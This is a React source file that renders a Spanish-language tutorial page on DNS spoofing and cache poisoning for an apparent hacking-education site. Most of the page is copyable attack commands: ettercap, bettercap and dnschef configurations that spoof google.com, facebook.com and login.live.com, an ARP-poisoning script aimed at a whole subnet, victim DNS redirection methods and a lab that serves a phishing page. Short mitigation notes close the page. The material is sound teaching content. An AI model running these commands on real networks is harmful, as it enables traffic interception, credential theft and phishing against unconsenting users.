// frontend/src/components/Hackademy/pages/DNSSpoofing.jsx
import React, { useState } from 'react';
import './pages.css';

const DNSSpoofing = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Redes &gt; DNS Spoofing
        </div>
        <h1 className="tutorial-title">DNS Spoofing y Cache Poisoning</h1>
        <p className="tutorial-subtitle">
          Ataques a servidores DNS y envenenamiento de caché para redirección de tráfico
        </p>
        <div className="tutorial-meta">
          <span>🕒 12 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Redes, DNS, Man-in-the-Middle, Pentesting</span>
        </div>
      </header>

      <main className="tutorial-content">
        
        <div className="note-box">
          <strong>🎣 DNS Spoofing:</strong> 
          Técnica para suplantar respuestas DNS legítimas y redirigir tráfico a servidores maliciosos. 
          Permite interceptar credenciales, realizar phishing y ataques man-in-the-middle.
        </div>

        <h2>Conceptos Básicos DNS</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Comandos DNS básicos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('nslookup google.com\ndig google.com A\nhost google.com', 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Resolución DNS básica
nslookup google.com
dig google.com A
host google.com

# Consultar servidor DNS específico
dig @8.8.8.8 google.com

# Tipos de registros DNS
A      → IPv4 address
AAAA   → IPv6 address  
MX     → Mail servers
CNAME  → Alias
TXT    → Text records
NS     → Name servers

# Ver cache DNS local (Linux)
systemd-resolve --statistics
# Windows
ipconfig /displaydns`}
          </code></pre>
        </div>

        <h2>Herramientas para DNS Spoofing</h2>

        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Herramienta</th>
                <th>Propósito</th>
                <th>Comando</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>ettercap</strong></td>
                <td>ARP poisoning + DNS spoofing</td>
                <td>ettercap -T -i eth0 -M arp</td>
              </tr>
              <tr>
                <td><strong>dnschef</strong></td>
                <td>Proxy DNS falso</td>
                <td>dnschef --fakeip=192.168.1.100</td>
              </tr>
              <tr>
                <td><strong>bettercap</strong></td>
                <td>Framework moderno</td>
                <td>bettercap -iface eth0</td>
              </tr>
              <tr>
                <td><strong>scapy</strong></td>
                <td>Python packet crafting</td>
                <td>Script personalizado</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>DNS Spoofing con Ettercap</h2>

        <h3>1. Configuración Básica</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ettercap GUI y terminal</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('ettercap -T -i eth0 -M arp /192.168.1.1// /192.168.1.100//', 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. Editar archivo de configuración
sudo nano /etc/ettercap/etter.dns

# Añadir entradas DNS falsas
google.com A 192.168.1.100
*.google.com A 192.168.1.100
facebook.com A 192.168.1.100

# 2. Iniciar ARP poisoning
ettercap -T -i eth0 -M arp /192.168.1.1// /192.168.1.100//

# Opciones:
# -T = Text mode (sin GUI)
# -i = Interface
# -M arp = ARP poisoning mode
# /target1// /target2// = Victimas

# 3. Activar DNS spoofing
# En ettercap, presionar 'p' para plugins
# Luego 'd' para dns_spoof

# 4. Ver tráfico interceptado
# Presionar 'h' para ayuda, 'q' para salir`}
          </code></pre>
        </div>

        <h3>2. DNS Spoofing Automático</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Script completo con ettercap</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('echo "google.com A 192.168.1.100" >> /etc/ettercap/etter.dns\nettercap -T -q -i eth0 -M arp:remote -P dns_spoof', 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`#!/bin/bash
# Script DNS spoofing automático

# Configurar DNS falsos
echo "google.com A 192.168.1.100" >> /etc/ettercap/etter.dns
echo "*.google.com A 192.168.1.100" >> /etc/ettercap/etter.dns
echo "facebook.com A 192.168.1.100" >> /etc/ettercap/etter.dns
echo "login.live.com A 192.168.1.100" >> /etc/ettercap/etter.dns

# Habilitar IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Iniciar ettercap (modo silencioso)
ettercap -T -q -i eth0 -M arp:remote -P dns_spoof /192.168.1.1// /192.168.1.0/24//

# Explicación opciones:
# -q = Quiet mode
# -M arp:remote = ARP poisoning one-way
# -P dns_spoof = Activar plugin DNS spoofing
# /192.168.1.1// = Gateway
# /192.168.1.0/24// = Toda la red`}
          </code></pre>
        </div>

        <h2>DNS Spoofing con Bettercap</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Bettercap - Moderno y potente</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('bettercap -iface eth0\nnet.probe on\nset dns.spoof.domains google.com,facebook.com\ndns.spoof on', 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
<pre><code>
{`# 1. Iniciar bettercap
bettercap -iface eth0

# 2. Descubrir hosts en red
net.probe on

# 3. Ver hosts descubiertos
net.show

# 4. Configurar ARP spoofing
set arp.spoof.targets 192.168.1.100
arp.spoof on

# 5. Configurar DNS spoofing
set dns.spoof.domains google.com,facebook.com,*.microsoft.com
set dns.spoof.address 192.168.1.50  # Tu IP maliciosa
dns.spoof on

# 6. Activar sniffer (opcional)
net.sniff on

# 7. Comandos útiles
help                  # Ver todos comandos
clear                 # Limpiar pantalla
quit                  # Salir

# Script completo en un comando:
bettercap -eval "set dns.spoof.domains google.com,facebook.com; set dns.spoof.address 192.168.1.50; dns.spoof on"`}
</code></pre>
        </div>

        <h2>DNSChef - Proxy DNS Simple</h2>

        <h3>1. Configuración Rápida</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>DNSChef para pruebas</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('dnschef --fakeip=192.168.1.100 --fakedomains=google.com,facebook.com -i 0.0.0.0', 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Instalar (si no está)
pip install dnschef

# 1. Modo básico (redirige todo a tu IP)
dnschef --fakeip=192.168.1.100

# 2. Redirigir dominios específicos
dnschef --fakeip=192.168.1.100 --fakedomains=google.com,facebook.com

# 3. Escuchar en IP específica
dnschef --fakeip=192.168.1.100 --interface=192.168.1.50

# 4. Configurar archivo de dominios
# Crear archivo domains.txt:
google.com=192.168.1.100
*.google.com=192.168.1.100
facebook.com=192.168.1.100

# Ejecutar:
dnschef --file domains.txt

# 5. Modo debug (ver queries)
dnschef --fakeip=192.168.1.100 --debug`}
          </code></pre>
        </div>

        <h3>2. Configurar Víctima para usar DNSChef</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Redirigir DNS de víctima</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('# En Linux víctima:\nsudo nano /etc/resolv.conf\nnameserver 192.168.1.50', 'code6')}
            >
              {copied === 'code6' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# MÉTODO 1: Cambiar DNS manualmente (víctima Linux)
sudo nano /etc/resolv.conf
# Añadir:
nameserver 192.168.1.50  # IP atacante

# MÉTODO 2: DHCP Spoofing (asignar DNS automáticamente)
# Usar herramientas como dhcpgroom, Yersinia

# MÉTODO 3: DNS Hijacking en router
# Acceder router (credenciales default/admin)
# Cambiar DNS settings del router

# MÉTODO 4: Para pruebas locales (tu máquina)
# Editar /etc/hosts (Linux/Mac) o C:\\Windows\\System32\\drivers\\etc\\hosts
192.168.1.100 google.com
192.168.1.100 www.google.com

# Verificar resolución DNS en víctima:
nslookup google.com
# Debe mostrar IP falsa (192.168.1.100)`}
          </code></pre>
        </div>

        <h2>DNS Cache Poisoning</h2>

        <div className="warning-box">
          <strong>⚠️ DNS CACHE POISONING:</strong>
          <ul>
            <li><strong>Objetivo:</strong> Envenenar cache de servidor DNS recursivo</li>
            <li><strong>Impacto:</strong> Todos los clientes del servidor afectados</li>
            <li><strong>Dificultad:</strong> Alta - requiere prediction de transaction ID</li>
            <li><strong>Protección:</strong> DNSSEC, random source ports, ID randomization</li>
          </ul>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Conceptos de cache poisoning</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('dnsspoof -i eth0 -f hosts.txt\n# Kaminsky attack: prediction de transaction IDs', 'code7')}
            >
              {copied === 'code7' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
<pre><code>
{`# CACHE POISONING vs SPOOFING:
# Spoofing: Respuesta falsa a cliente específico
# Poisoning: Infectar cache de servidor DNS (afecta a todos)

# Herramientas para cache poisoning:
# 1. dnsspoof (parte de dsniff suite)
dnsspoof -i eth0 -f hosts.txt

# 2. Metasploit auxiliary module
use auxiliary/spoof/dns/bailiwicked_host
set DOMAIN google.com
set NEWADDR 192.168.1.100
run

# 3. Scapy para ataques personalizados
from scapy.all import *
# Craft DNS response con transaction ID predecible

# ATAQUE KAMINSKY (2008):
# 1. Query para nombre no existente: xyz123.google.com
# 2. Enviar múltiples respuestas falsas con diferentes IDs
# 3. Si una coincide, cache envenenado para todo google.com
# 4. Modern DNS servers: random IDs y ports (más difícil)

# MITIGACIONES:
# - DNSSEC (Digital signatures)
# - Random transaction IDs  
# - Random source ports
# - 0x20 encoding (case randomization)
# - Response rate limiting`}
</code></pre>
        </div>

        <h2>Ejercicio Práctico</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Lab DNS Spoofing básico</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('# 1. Configurar etter.dns\n# 2. Iniciar ARP poisoning\n# 3. Activar DNS spoofing\n# 4. Verificar con víctima', 'code8')}
            >
              {copied === 'code8' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
<pre><code>
{`# LAB: DNS SPOOFING EN RED LOCAL

# REQUISITOS:
# - Máquina atacante (Kali)
# - Máquina víctima (cualquier OS)
# - Misma red LAN

# PASO 1: CONFIGURAR DNS FALSOS
sudo nano /etc/ettercap/etter.dns
# Añadir:
evil.com A 192.168.1.50
*.evil.com A 192.168.1.50
google.com A 192.168.1.50

# PASO 2: ACTIVAR IP FORWARDING
echo 1 > /proc/sys/net/ipv4/ip_forward

# PASO 3: INICIAR ARP POISONING
ettercap -T -i eth0 -M arp:remote /192.168.1.1// /192.168.1.100//

# PASO 4: ACTIVAR DNS SPOOFING
# En ettercap, presionar 'p' luego 'd' para dns_spoof

# PASO 5: EN VÍCTIMA
nslookup google.com
# Debe mostrar: 192.168.1.50 (tu IP)

# PASO 6: SERVER WEB FALSO (opcional)
# En atacante, servir página phishing:
sudo python3 -m http.server 80

# Víctima navega a google.com → ve tu página phishing`}
</code></pre>
        </div>

        <h2>Herramientas Adicionales</h2>

        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Herramienta</th>
                <th>Tipo</th>
                <th>Uso</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>Responder</strong></td>
                <td>LLMNR/NBT-NS Poisoning</td>
                <td>Windows network poisoning</td>
              </tr>
              <tr>
                <td><strong>MITMf</strong></td>
                <td>Framework MITM</td>
                <td>Multi-tool para ataques</td>
              </tr>
              <tr>
                <td><strong>Scapy</strong></td>
                <td>Packet crafting</td>
                <td>DNS packets personalizados</td>
              </tr>
              <tr>
                <td><strong>Burp Suite</strong></td>
                <td>Web proxy</td>
                <td>+ DNS spoofing para web apps</td>
              </tr>
              <tr>
                <td><strong>FakeDns</strong></td>
                <td>Python script</td>
                <td>Simple DNS server falso</td>
              </tr>
            </tbody>
          </table>
        </div>

        <div className="note-box">
          <strong>🔒 PROTECCIÓN CONTRA DNS SPOOFING:</strong>
          <ul>
            <li><strong>DNSSEC:</strong> Firmas digitales para respuestas DNS</li>
            <li><strong>DNS over HTTPS/TLS:</strong> Cifrado de queries DNS</li>
            <li><strong>Hardcoded DNS:</strong> Usar 8.8.8.8, 1.1.1.1 directamente</li>
            <li><strong>Monitor ARP tables:</strong> Detectar ARP poisoning</li>
            <li><strong>Network segmentation:</strong> Limitar broadcast domains</li>
            <li><strong>Static ARP entries:</strong> Entradas ARP estáticas para servidores críticos</li>
          </ul>
        </div>

      </main>

      <footer className="tutorial-navigation">
        <a href="/hackademy/hash-cracking" className="nav-button prev">
          ← Hash Cracking con John the Ripper
        </a>
        <a href="/hackademy/digital-forensics" className="nav-button next">
          Forensics Básico con Autopsy →
        </a>
      </footer>
    </div>
  );
};

export default DNSSpoofing;